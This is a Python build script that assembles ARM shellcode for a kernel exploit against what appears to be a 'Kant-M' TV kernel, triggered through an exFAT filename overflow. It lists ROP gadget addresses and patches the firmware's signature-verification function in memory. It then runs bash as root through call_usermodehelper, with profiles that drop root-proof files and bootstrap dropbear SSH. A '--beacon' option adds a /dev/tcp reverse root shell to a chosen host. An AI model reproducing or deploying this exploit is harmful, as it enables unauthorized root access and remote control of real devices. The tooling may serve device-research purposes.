#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-only
# Kant-M adaptation; see docs/PROVENANCE.md.
"""Build the fixed-cave kernel stage for the Kant-M (T-KTMAKUC) kernel.

Kant-M chain addresses (all instruction-verified against the shipped
kernel.bin, base 0xc0008000, and cross-checked via __ksymtab where exported):

    coherent      0xc001bfbc  v7_coherent_kern_range
    umh           0xc00389c4  call_usermodehelper
    park          0xc0506f44  schedule_timeout_uninterruptible
    uep           0xc0211c70  SfdUepVerifyFileSignature
    ldm_ip        0xc051adec  ldm ip,{r2,r3,r4,r7,r8,sb,sl,sp,lr,pc}
    trampoline    0xc0417e58  mov r6,r4; blx r9
    copy_window   0xc0100904  mov r2,r5; mov r1,ip; mov r0,r6; blx r3
    memcpy        0xc023e740
    save_r1       0xc00a27b8  str r1,[r4]; sub sp,fp,#0x1c; ldm ...
    flush_wrapper 0xc001254c  add r1,r4,#0x1c; mov r0,r4; bl coherent; ...

This tool uses clang's integrated ARM assembler (no arm-none-eabi toolchain on
this host) and extracts .text with pyelftools.

Every u16 is checked: a 0x0000 halfword would terminate that 30-byte exFAT
name fragment before the remaining bytes were copied.
"""
import argparse
import os
import shutil
import struct
import subprocess
import tempfile

# Proof command. Runs entirely on bash builtins so that a no-UEP profile
# needs no unsigned executable: a UEP block would otherwise stop `sleep`,
# `cat`, `mount` etc. It polls for up to 18 s because storaged may still be
# mounting p2 when the trigger fires; `$SECONDS` and `read -t` are builtins.
# Only vfat/msdos mounts are targeted: writing to the parked exFAT trigger
# volume risks deadlocking on the lock held by the parked scan thread.
PROOF_COMMAND = (
    "echo KERNEL-STAGE-OK >/dev/console 2>/dev/null;"
    "s=$SECONDS;"
    "while [ $((SECONDS-s)) -lt 18 ];do n=0;"
    "while read d m t r;do case $t in vfat|msdos)"
    "{ echo \"PID=$$ MNT=$m TYPE=$t\";echo \"EUID=$EUID\";"
    "while read l;do case $l in Uid:*)echo \"$l\";;esac;done </proc/self/status;"
    "echo MOUNTS:;while read a b c e;do echo \"$a $b $c\";done </proc/mounts;"
    "} >\"$m/ROOT_PROOF.txt\" 2>/dev/null&&n=$((n+1));;esac;done </proc/mounts;"
    "[ $n -gt 0 ]&&break;read -t 1 -r _ </dev/zero 2>/dev/null;"
    "done"
)

# Minimal kernel command: mount the payload partition ourselves (the glob over
# /opt/media/* found nothing, so storaged is not auto-mounting p2), then source
# the dropbear bootstrap.  Kept short (overflow ~1.83 KB, no loop).
DROPBEAR_COMMAND = (
    "mkdir -p /mnt;mount /dev/sda2 /mnt 2>/dev/null;[ -r /mnt/stage1.sh ]&&. /mnt/stage1.sh"
)

DD_MARKER_COMMAND = (
    "printf KANTKM-BASH-OK|/usr/bin/dd of=/dev/sda bs=1 seek=2048 "
    "conv=notrunc,fsync 2>/dev/null"
)

# Diagnostic: dump kernel mount/partition state to the raw stick.  One small
# signed command (overflow size in the same class as the working marker).
DIAG_COMMAND = (
    "printf KANTKM-Z-CMD|/usr/bin/dd of=/dev/sda bs=1 seek=2048 conv=notrunc,fsync 2>/dev/null;"
    "cat /proc/mounts /proc/partitions|/usr/bin/dd of=/dev/sda bs=1 seek=4096 "
    "conv=notrunc,fsync 2>/dev/null"
)

KANT_M_BASE = {
    "coherent": 0xC001BFBC,
    "umh": 0xC00389C4,
    "park": 0xC0506F44,
    "path": "/bin/bash",
}

PROFILES = {
    "kant-m": {
        **KANT_M_BASE,
        "uep": None,
        "command": PROOF_COMMAND,
    },
    "kant-m-uep": {
        **KANT_M_BASE,
        "uep": 0xC0211C70,
        "command": PROOF_COMMAND,
    },
    # Validated SSH-root variant: patch UEP in RAM, mount p2, run stage1.sh.
    "kant-m-dropbear": {
        **KANT_M_BASE,
        "uep": 0xC0211C70,
        "command": DROPBEAR_COMMAND,
    },
    # Control for the instrumented command without the UEP patch: signed
    # binaries still run, so markers A-C should appear if the payload fits.
    "kant-m-dropbear-nouep": {
        **KANT_M_BASE,
        "uep": None,
        "command": DROPBEAR_COMMAND,
    },
    # Diagnostic: userspace writes "KANTKM-BASH-OK" to offset 2048 of the stick
    # via the signed /usr/bin/dd.  Appears iff the kernel chain reaches
    # call_usermodehelper and bash, independent of p2 mounting.
    "kant-m-marker": {
        **KANT_M_BASE,
        "uep": None,
        "command": DD_MARKER_COMMAND,
    },
    # Diagnostic: same raw marker, but with the UEP gate patched first, to
    # isolate a bad UEP patch from payload-size/command problems.
    "kant-m-uepmarker": {
        **KANT_M_BASE,
        "uep": 0xC0211C70,
        "command": DD_MARKER_COMMAND,
    },
    "kant-m-diag": {
        **KANT_M_BASE,
        "uep": None,
        "command": DIAG_COMMAND,
    },
}


def asm_string(s):
    """Escape a Python string for a GNU-as double-quoted .asciz directive."""
    out = s.replace("\\", "\\\\").replace('"', '\\"')
    if "\n" in out or "\r" in out:
        raise SystemExit("command must be a single line")
    return out


def emit(profile, beacon=None, command_override=None):
    p = dict(PROFILES[profile])
    if command_override is not None:
        p["command"] = command_override
    if beacon:
        host, port = beacon.rsplit(":", 1)
        if not port.isdigit() or any(c not in "0123456789abcdefABCDEF:." for c in host):
            raise SystemExit("--beacon must be a numeric IP address and port")
        # Guarded: if the beacon cannot connect, the proof command still runs.
        p["command"] = (
            f"if exec 9<>/dev/tcp/{host}/{port} 2>/dev/null;then "
            "echo KERNEL-STAGE-OK >&9;"
            "/bin/bash -i <&9 >&9 2>&9 & exec 9>&-;"
            "fi;" + p["command"]
        )
    patch = ""
    if p["uep"] is not None:
        patch = f"""
    ldr     r0, uep_addr
    ldr     r1, uep_word0
    str     r1, [r0]
    ldr     r1, uep_word1
    str     r1, [r0, #4]
    add     r1, r0, #8
    ldr     r3, coherent_addr
    blx     r3
"""
    return f""".syntax unified
.arm
.global _start
.section .text
_start:
{patch}
    ldr     r4, saved_ip_addr
    ldr     sp, [r4]
    sub     sp, sp, #256
    adr     r0, path
    str     r0, [sp, #16]
    adr     r4, arg_c
    str     r4, [sp, #20]
    adr     r4, command
    str     r4, [sp, #24]
    mov     r4, #1
    sub     r4, r4, #1
    str     r4, [sp, #28]
    add     r1, sp, #16
    mov     r2, #1
    sub     r2, r2, #1
    mov     r3, #1
    sub     r3, r3, #1
    ldr     r4, umh_addr
    blx     r4
1:  movw    r0, #0xffff
    movt    r0, #0x7fff
    ldr     r4, park_addr
    blx     r4
    b       1b

path:       .asciz "{asm_string(p['path'])}"
arg_c:      .asciz "-c"
command:    .asciz "{asm_string(p['command'])}"
    .balign 4, 0x41
coherent_addr: .word 0x{p['coherent']:08x}
umh_addr:      .word 0x{p['umh']:08x}
park_addr:     .word 0x{p['park']:08x}
saved_ip_addr: .word 0xc0008d00
""" + (f"""uep_addr:       .word 0x{p['uep']:08x}
uep_word0:      .word 0xe3a00002
uep_word1:      .word 0xe12fff1e
""" if p["uep"] is not None else "")


def extract_text(obj_path):
    from elftools.elf.elffile import ELFFile
    with open(obj_path, "rb") as f:
        e = ELFFile(f)
        sec = e.get_section_by_name(".text")
        if sec is None:
            raise SystemExit("assembled object has no .text")
        return sec.data()


def disasm(blob, base=0):
    from capstone import Cs, CS_ARCH_ARM, CS_MODE_ARM
    md = Cs(CS_ARCH_ARM, CS_MODE_ARM)
    for i in md.disasm(blob, base):
        print(f"{i.address:08x}: {i.bytes.hex():<10} {i.mnemonic:<8} {i.op_str}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--profile", choices=PROFILES, default="kant-m-dropbear")
    ap.add_argument("--out", required=True)
    ap.add_argument("--beacon", help="optional targeted TCP root shell at HOST:PORT")
    ap.add_argument("--command", help="override the bash -c command string")
    ap.add_argument("--keep-asm", help="write the generated .S here")
    ap.add_argument("--disasm", action="store_true")
    a = ap.parse_args()

    clang = shutil.which("clang")
    if not clang:
        raise SystemExit("clang not found")
    src_text = emit(a.profile, a.beacon, a.command)
    if a.keep_asm:
        open(a.keep_asm, "w").write(src_text)
        print(f"wrote {a.keep_asm}")
    with tempfile.TemporaryDirectory(prefix="kant-stage-") as td:
        src = os.path.join(td, "stage.S")
        obj = os.path.join(td, "stage.o")
        open(src, "w").write(src_text)
        subprocess.run(
            [clang, "-target", "armv7-none-eabi", "-march=armv7-a",
             "-c", src, "-o", obj],
            check=True)
        blob = extract_text(obj)

    if len(blob) % 4:
        raise SystemExit(f".text length {len(blob)} is not 4-byte aligned")
    zeros = [i for i in range(0, len(blob), 2)
             if struct.unpack_from("<H", blob, i)[0] == 0]
    if zeros:
        raise SystemExit(
            f"generated payload contains zero halfwords at "
            f"{[hex(x) for x in zeros]}")
    open(a.out, "wb").write(blob)
    print(f"wrote {a.out}: {len(blob)} bytes, zero_halfwords=[]")
    if a.disasm:
        disasm(blob)


if __name__ == "__main__":
    main()
